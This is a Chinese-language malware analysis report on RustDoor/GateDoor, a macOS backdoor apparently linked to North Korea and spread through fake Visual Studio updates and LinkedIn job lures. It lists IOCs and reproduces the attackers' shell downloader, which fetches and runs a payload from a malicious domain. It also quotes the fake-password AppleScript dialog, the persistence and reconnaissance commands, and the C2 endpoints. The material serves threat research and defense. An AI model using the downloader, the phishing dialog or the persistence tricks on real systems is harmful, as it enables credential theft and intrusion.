# [APT] RustDoor与GateDoor伪装Visual Studio更新的朝鲜关联macOS后门

* **攻击类型**：APT 供应链与社交工程定向后门攻击（DPRK-Linked macOS Backdoor / Thiefbucket / RustDoor）— 伪造 Visual Studio 更新补丁或借 LinkedIn 虚假 DeFi 招聘编程题（`.csproj` 嵌入恶意 Bash 指令）投递，利用 AppleScript/Shell 一阶段脚本下载并打开保密协议 PDF 掩饰，弹出高仿 Visual Studio/Lark 等品牌图标的假密码框套取管理员口令并实施文档、私钥与浏览器数据窃密
* **活跃时间与地区**：2023 年 10 月 13 日出现早期虚假招聘投递（`Jobinfo.app.zip`）；2023 年 11 月 2 日出现 Variant Zero、11 月 22 日出现 Variant 1、11 月 30 日出现 Variant 2，持续活跃至 2024 年 2 月（Bitdefender 披露）及 2024 年 9 月（FBI 预警与 Jamf Threat Labs 披露新变体与 Objective-C 重写版） · 全球范围（重点波及加密货币、Web3/DeFi 企业及软件研发人员） · Bitdefender 确认受害者中包含多家加密货币公司；单次行动至少投递 34+ 个 Mach-O 二进制变体及 4 个 Golang 环境侦察二进制，且至少 3 个 RustDoor C2 服务器在基础设施层面与 Windows 勒索生态存在交叉关联
* **涉事软件与样本**：
  * **威胁家族与别名**：`Trojan.MAC.RustDoor.*` / `Thiefbucket` / `GateDoor`（关联 DPRK 朝鲜威胁活动；部分基础设施与 BlackBasta、ALPHV/BlackCat 曾用服务器存在关联）
  * **伪装文件名与诱饵载体**：`VisualStudioUpdater`、`VisualStudioUpdater_Patch`、`VisualStudioUpdating`、`visualstudioupdate`、`Previewers`、`zshrc2`、`DO_NOT_RUN_ChromeUpdates`、`Jobinfo.app.zip` / `Jobinfo.zip`（开发者签名 TeamID `X43S7HF655`，Bundle ID `com.id.jobinfo`，内含 `CocoaAppletAppDelegate.scpt` 与 `main.scpt`）、Fake Visual Studio C# 编程面试项目（Slack 转 CSV 工具，SHA-1 `51a88646f9770e09b3505bd5cbadc587abb952ba`）、`VisualStudioHelper`、`zsh_env`、`localfile.x64`；动态图标冒用目标涵盖 `Visual Studio`、`Google Chrome`、`Lark`（飞书）、`Finder`
  * **恶意下载域、诱饵站与 C2**：下载域 `turkishfurniture[.]blog`（`job.pdf` / `Previewers`）、`sarkerrentacars[.]com`（`/zshrc`）、`linksammosupply[.]com`（`/zshrc2`、`/VisualStudioUpdaterLs2`、`/VisualStudioUpdater`）、`taurihostmetrics[.]com`；C2 服务器 `maconlineoffice[.]com`、`serviceicloud[.]com`、`193.29.13[.]167`、`88.214.26[.]22`、`wiresapplication[.]com`（`VisualStudioHelper`）、`juchesoviet48[.]com`（`zsh_env`）
  * **报告披露哈希（MD5 / SHA-1）**：下载器包 `e7cab6f2be47940bf36e279bbec54ec7`（`Jobinfo.app.zip`）、`26d6a7e3507edf9953684d367dcd44bd`、`775851f86cbde630808ff6d2cf8cedbf`；下载脚本 `784d3a3a51ff811b4035ac72a9122ed3`（`Trojan.MAC.Downloader.BK`）、`3fe70007c81f6938d872f0acdc7703ff`（`Downloader.BJ`）、`b74a98c673102db8f63e8139041728f5`（`Downloader.BL`）；后门 MD5 `6dd3a3e4951d34446fe1a5c7cdf39754` / `90a517c3dab8ceccf5f1a4c0f4932b1f` / `f5774aca722e0624daf67a2da5ec6967`（`VisualStudioUpdater_Patch`）、`b67bba781e5cf006bd170a0850a9f2d0`（`VisualStudioUpdating`）、`52a9d67745f153465fac434546007d3a`（`Previewers`）、`30b27b765878385161ca1ee71726a5c6`（`DO_NOT_RUN_ChromeUpdates`）、`05a8583f36599b5bc93fa3c349e89434` / `5d0c62da036bbe375cb10659de1929e3` / `68e0facbf541a2c014301346682ef9ca`（`VisualStudioUpdater`）；Golang 侦察二进制（`DataCollector` / `psaux` / `erp_soft`）`a91f92bb993fad6ccbd3fd4bb953f963`、`abdfe38311b621f54511b2afa434266e`、`95a42a8c422c333c60467460479c66ba`、`08ae923c3c6b7e94b61402ae8c0c396b`
  * **本地归档实样 SHA-256**：
    * `5763ab1ccadc2724d6ec728926eb4dc574a6005a8456a65035dee5edb3cc2a0a`（`VisualStudioUpdater_Patch`，`6,964,136` 字节 Universal Fat Mach-O，归档 SHA-256 `28f3d0e04cecd1e87f2aaa2f37e0c5ac76a32d55f6e6c2039afe64e29d433419`，已入库 `样本总库_All_Samples`）
    * `baa676b671e771bf04b245e648f49516b338e1f49cbd9b4d237cc36d57ab858d`（`localfile.x64`，`3,022,328` 字节 `x86_64` Rust Mach-O，已入库 `样本总库_All_Samples`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：LinkedIn 虚假招聘 / 伪装 IDE 更新补丁定向接触

* **行为序列与强迫交互**：
  1. **LinkedIn 加密招聘诱骗线（Jamf Threat Labs 披露，2024 年 9 月）**：攻击者事先调研目标社交媒体动态，在 LinkedIn 上注册 0 关注者新号，冒充去中心化金融（DeFi）科技公司 `ston.fi` 的 HR 招聘团队成员主动联系加密货币公司研发人员，以“入职前技术考核（pre-employment test）”名义向目标发送一个压缩的 Visual Studio C# 编程挑战项目（声称任务是将 Slack 消息转换为 CSV 格式，SHA-1 `51a88646f9770e09b3505bd5cbadc587abb952ba`）。
  2. **虚假职位邀请与直接投递假更新线（Bitdefender 披露，2023 年 10 月–2024 年 2 月）**：早期样本通过 `Jobinfo.app.zip` / `Jobinfo.zip` 伪装工作岗位信息文档（其中包含由开发者 ID `X43S7HF655` 签名的 `com.id.jobinfo` 应用包，内嵌编译 AppleScript `CocoaAppletAppDelegate.scpt` 与 `main.scpt`）；后续主干后门则直接以无封装的裸 FAT Mach-O（同时包含 `x86_64` 与 `ARM` 架构）伪装成 `VisualStudioUpdater`、`VisualStudioUpdater_Patch`、`VisualStudioUpdating` 或 `DO_NOT_RUN_ChromeUpdates` 投递给开发者。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Jamf / FBI 披露之招聘话术）】**
> * 攻击者在 LinkedIn 冒充去中心化金融科技公司 `ston.fi` 的 HR 招聘人员，要求目标开发工程师完成一项常规的“入职前编程测试（pre-employment test）”，具体任务为在 Visual Studio 中打开并编译运行一个将 Slack 消息转为 CSV 格式的 C# 练习工程。

#### 阶段 2：编译/运行触发一阶段脚本，打开保密协议 PDF 掩饰并拉取二阶段后门

* **行为序列与强迫交互**：
  1. **Shell / AppleScript 下载与 PDF 视觉掩护（Bitdefender 披露）**：在 `Jobinfo` 系列样本中，目标运行附带的 Shell 脚本或编译 AppleScript 后，脚本首先切换到 `/tmp` 目录，静默下载并立即用 `open` 打开一份名为 `job.pdf` 的保密协议（Confidentiality Agreement）文件吸引受害者阅读；与此同时，脚本转入 `/Users/$(whoami)/` 下载二阶段 Mach-O 后门（如 `https://turkishfurniture.blog/Previewers`），赋予可执行权限 `chmod +x` 并直接运行。
  2. **`.csproj` 构建钩子静默拉取（Jamf 披露）**：当开发者在 Visual Studio 中构建那份看似无害的 C# 面试项目时，埋藏在两个独立 `.csproj` 工程文件中的恶意 Bash 构建指令立即触发，将工作目录切换至根目录并经 `curl` 从 `taurihostmetrics[.]com` 下载两个二阶段载荷 `VisualStudioHelper` 与 `zsh_env`，随后赋予执行权限、设为隐藏并启动运行。
* **真实诱骗原话 / 界面文案**：

> **【恶意下载脚本实录（Bitdefender 报告截图）】**
> ```sh
> #!/bin/sh
> cd /tmp
> curl -O -s https://turkishfurniture.blog/job.pdf
> open job.pdf
> cd "/Users/$(whoami)/"
> curl -O -s https://turkishfurniture.blog/Previewers
> chmod +x Previewers
> ./Previewers
> ```

![阶段 2 实景（报告原图）：Bitdefender 披露的 RustDoor 一阶段 Shell 下载脚本，通过下载并打开 job.pdf 保密协议分散注意力，同时拉取并执行 Previewers 后门](../assets/report_screenshots/p5_apt/www-bitdefender-com-fba202d93a_ce12f035.png)

#### 阶段 3：端内上下文感知品牌图标劫持，弹出假 Visual Studio / 办公软件密码框

* **行为序列与强迫交互**：
  1. **利用内嵌 JSON 策略动态冒用本机软件图标与弹窗诱骗（Jamf & 本地实样 `baa676b6`）**：二阶段载荷（如 `VisualStudioHelper` 及本地实样 `localfile.x64`）内嵌 JSON 配置文件，启用 `dialog_version: 2`、`password_validation_version: 2`、`check_valid_pass` 与 `files: true` 选项，并预设多个品牌应用条目（含 `Visual Studio`、`Google Chrome`、`Lark` 飞书、`Finder`）。当开发者构建项目或运行工具时，后门借助 AppleScript（`osascript -e 'display dialog ...'`，对应命令行参数 `--dialog`）按目标本机环境读取对应 `.app/Contents/Resources/*.icns` 原版图标，在屏幕上弹出高仿“Visual Studio Setup / 编译权限申请”的密码输入对话框。
  2. **高强迫交互设计**：在本地 `localfile.x64` 记录的策略中，弹窗不仅动态填入当前 macOS 登录用户名、借口“Visual Studio 需要权限以编译项目”，还刻意取消“Cancel”按钮而仅保留单一 `Continue` 按钮，配置 `giving up after 150`（150 秒持久等待）与 `with hidden answer` 密文遮罩；随后调用本地 `dscl ... authonly` 校验口令真伪并将正确管理员密码写入隐藏文件。
* **真实诱骗原话 / 界面文案**：

> **【假 Visual Studio 授权密码弹窗原话（localfile.x64 配置记录 & Jamf 报告核验）】**
> * `"Visual Studio requires permission \nto compilation projects. \nPlease enter password for <username>"`（直译：“Visual Studio 需要权限以编译项目。请输入 <username> 的密码”）
> * 单按钮持久交互参数：`default answer "" with icon POSIX file "" buttons {"Continue"} default button "Continue" giving up after 150 with title "" with hidden answer`

#### 阶段 4：多机制隐身持久化、环境侦察与研发私钥/加密资产窃密

* **行为序列与强迫交互**：
  1. **多路径持久化驻留**：根据内嵌 JSON 开关（`lock_in_cron`、`lock_in_launch`、`lock_in_dock`、`lock_in_rc`），后门灵活采取四种驻留手段：
     - 写入 `LaunchAgents` plist 并调用 `launchctl load -w <path_to_plist_file>` 实现登录自启；
     - 注册 `cron` 定时任务（`VisualStudioHelper` 采用此方式）；
     - 篡改 `~/.zshrc` 或 `.config/zsh` 并配合 `chflags hidden` 隐藏载体（`zsh_env` 在开发者每次打开终端时自动拉起后门）；
     - 调用 `defaults write com.apple.dock persistent-apps -array-add` 与 `killall Dock` 将自身钉入 Dock 栏。
  2. **全量主机制指纹与 Golang 辅助侦察**：主后门调用 `sysctl` 采集 `machdep.cpu.vendor`、`machdep.cpu.brand_string`、`kern.osproductversion`、`hw.cpufrequency` 及 `pwd`、`hostname`，发送 `POST /gateway/register` 注册获取 Victim ID；同期投放的 Golang 侦察组件（`DataCollector`、`psaux`、`erp_soft`）运行 `system_profiler SPSoftwareDataType SPHardwareDataType`、`networksetup -listallnetworkservices`、`networksetup -listallhardwareports`、`launchctl list`、`diskutil list` 与 `sysctl -a` 摸清主机与网络拓扑。
  3. **内嵌 AppleScript 定向搜刮开发私钥、笔记与浏览器数据**：Variant 2 及后续载荷利用内嵌 AppleScript 扫描 `Documents` 与 `Desktop` 目录及 Apple Notes 数据库 `/Users/<user>/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`，按大小与扩展名白名单定向复制高敏文件（`.txt`、`.rtf`、`.doc`、`.xls`、`.xlsx`、`.png`、`.pdf`、`.pem`、`.asc`、`.ppk`、`.rdp`、`.zip`、`.sql`、`.ovpn`、`.kdbx`、`.conf`、`.key`、`.json`）及 Safari `Cookies.binarycookies`，打包为 `<username>_home.zip` 经 `/tasks/upload_file` 回传 C2（`wiresapplication[.]com` / `juchesoviet48[.]com` / `maconlineoffice[.]com` 等）。部分后续 Objective-C 重写版还新增 Spotlight 快速检索与 `--bin` 自删除功能。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的界面文案（纯后台窃密与指令交互）。

---

### 真实样本静态逆向与代码对抗特征

1. **C2 通信协议、远控指令与暴露端点（Bitdefender & Jamf 披露）**
   * **核心远控指令集**：支持 `ps`、`shell`、`cd`、`mkdir`、`rm`、`rmdir`、`sleep`、`upload`、`download`、`botkill`、`dialog`、`taskkill`，后续版本新增 Spotlight 检索、自我删除与调试开关（`--dialog`、`--bin` 等）。
   * **RESTful C2 交互接口**：
     - 注册：`POST /gateway/register`（提交 `hostname`、`os_version`、`pwd` 换取 Victim ID）
     - 心跳：`POST /gateway/report`（周期性上报 `id`）
     - 任务调度与文件回传：`/gateway/task`、`/tasks/upload_file`；研究团队亦在 C2 服务器上发现用于控制端管理的暴露接口 `GET /client/bots`、`GET /tasks/result/<task_id>`、`POST /tasks/create`、`GET /redoc`（默认未授权响应 `{"detail": "Not found"}`）。
2. **本地实样 `VisualStudioUpdater_Patch`（SHA-256 `5763ab1ccadc2724d6ec728926eb4dc574a6005a8456a65035dee5edb3cc2a0a`）静态逆向特征**
   * **文件结构与编译特征**：`6,964,136` 字节 Universal Fat Mach-O（魔数 `cafebabe`，含 `x86_64` 与 `arm64` 双架构），完全无代码签名与 Entitlements（`signed=false`）。字符串表残留 Rust 编译路径 `/Users/ms57/.cargo/registry/src/index[.]crates[.]io-6f17d22bba15001f/...`（依赖 `reqwest` 等库）及 `https://codeberg[.]org/flausch/gethostname[.]rs/issues`，以及片段化测试 URL `http://88[.]214[.]26[.]026/os_versionsrc/main[.]rspwdidgateway/`、`reportError: failed to change dir`。
   * **API 与框架导入**：链接 `Security`、`DiskArbitration`、`IOKit`、`SystemConfiguration` 四大系统框架，符号表导入 `_posix_spawnp`、`__posix_spawn_file_actions_adddup2`、`_posix_spawnattr_setpgroup`，用于静默派生并重定向子进程。
3. **本地实样 `localfile.x64`（SHA-256 `baa676b671e771bf04b245e648f49516b338e1f49cbd9b4d237cc36d57ab858d`）静态逆向特征**
   * **文件结构与框架特征**：`3,022,328` 字节 Rust 原生 `x86_64` Mach-O（`ncmds=29`，`sym_count=250`，无代码签名与 Entitlements），链接 `AppKit`、`QuartzCore`、`DiskArbitration`、`Security`、`SystemConfiguration`、`IOKit`，导入 `_posix_spawnp`、`_sysctl`、`_sysctlbyname`。
   * **明文交互与持久化字符串锚点**：二进制可打印串（5,020 条）中直接检出 `Password`、`dialog`、`osascript -e`、`text returned:`、`launchctl unload -w /Users//Library/LaunchAgents`、`.docks`、`icon.icns` 等片段；结合内嵌 JSON 策略记录，呈现了“动态劫持已安装品牌应用（Visual Studio / Google Chrome / Lark / Finder）图标 + 单按钮隐藏输入假密码框 + 钥匙串/Safari Cookie/私钥搜刮”的完整对抗逻辑。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Bitdefender Labs: New macOS Backdoor Written in Rust (RustDoor)](https://www.bitdefender.com/en-au/blog/labs/new-macos-backdoor-written-in-rust-shows-possible-link-with-windows-ransomware-group)
  * [Jamf Threat Labs: Targeted macOS Attacks Amid FBI Warnings](https://www.jamf.com/blog/jamf-threat-labs-observes-targeted-attacks-amid-fbi-warnings)
* **真实下载样本**：
  * **样本 1（VisualStudioUpdater_Patch Universal Fat 后门）**：SHA-256 `5763ab1ccadc2724d6ec728926eb4dc574a6005a8456a65035dee5edb3cc2a0a`（归档 SHA-256 `28f3d0e04cecd1e87f2aaa2f37e0c5ac76a32d55f6e6c2039afe64e29d433419`，来源 Objective-See 本地库） | 样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/RustDoor_5763ab1ccadc_RustDoor.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/RustDoor_5763ab1ccadc2724.bin`
  * **样本 2（localfile.x64 上下文感知假密码框 RustDoor）**：SHA-256 `baa676b671e771bf04b245e648f49516b338e1f49cbd9b4d237cc36d57ab858d`（MalwareBazaar 实样） | 样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/RustDoor_baa676b671e7_baa676b671e771bf04b245e648f49516b338e1f49cbd9b4d237cc36d57ab858d.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/RustDoor_baa676b671e771bf.macho`
